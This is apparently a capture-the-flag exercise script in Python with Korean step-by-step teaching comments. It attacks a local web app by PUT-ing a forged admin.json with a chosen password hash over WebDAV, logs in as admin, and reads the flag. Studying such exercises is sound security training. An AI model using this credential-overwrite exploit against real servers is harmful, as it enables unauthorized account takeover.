import requests
import hashlib
import json
# [A] json 모듈을 불러오세요 (딕셔너리 → 글자로 바꿀 때 필요)

TARGET = "http://localhost:8080"

admin_pw = 'admin'
admin_hash = hashlib.sha256(admin_pw.encode()).hexdigest()

exploit_json = {"no": 0, "id": "admin", "password": f"{admin_hash}"}

# ─────────────────────────────────────────
# [1] admin.json 덮어쓰기 (WebDAV PUT)
# ─────────────────────────────────────────
#  - data= 에는 "글자"가 들어가야 해요 → exploit_json을 json.dumps(...)로 감싸기
#  - (선택) headers={"Content-Type": "application/json"} 을 붙여도 좋아요
r = requests.put(TARGET + '/user/admin.json', data=json.dumps(exploit_json))
#  - 결과 확인: status_code 출력 → 201(새로 만듦) / 204(덮어씀)이면 성공
#  - 확인 2: 브라우저로 /user/admin.json 열어서 내 해시로 바뀌었는지 보기
print(r.status_code)

# ─────────────────────────────────────────
# [2] 세션 만들기 (로그인 쿠키 유지용)
# ─────────────────────────────────────────
#  - s = requests.???()   ← 지난번에 말한 그 클래스
s = requests.Session()

# ─────────────────────────────────────────
# [3] admin으로 로그인
# ─────────────────────────────────────────
#  - s.post(TARGET + '/login.php', data={...})
#  - data의 키 이름은 login.php가 $_POST['?']로 받는 이름과 똑같이!
#  - 비밀번호는 해시가 아니라 원래 글자 admin_pw
s.post(TARGET + '/login.php', data={'username': 'admin', 'password': 'admin'})

# ─────────────────────────────────────────
# [4] 플래그 받기
# ─────────────────────────────────────────
#  - 같은 s로 /flag.php 를 GET
#  - .text 를 출력 → DH{...} 🚩
res = s.get(TARGET + '/flag.php')
print(res.text)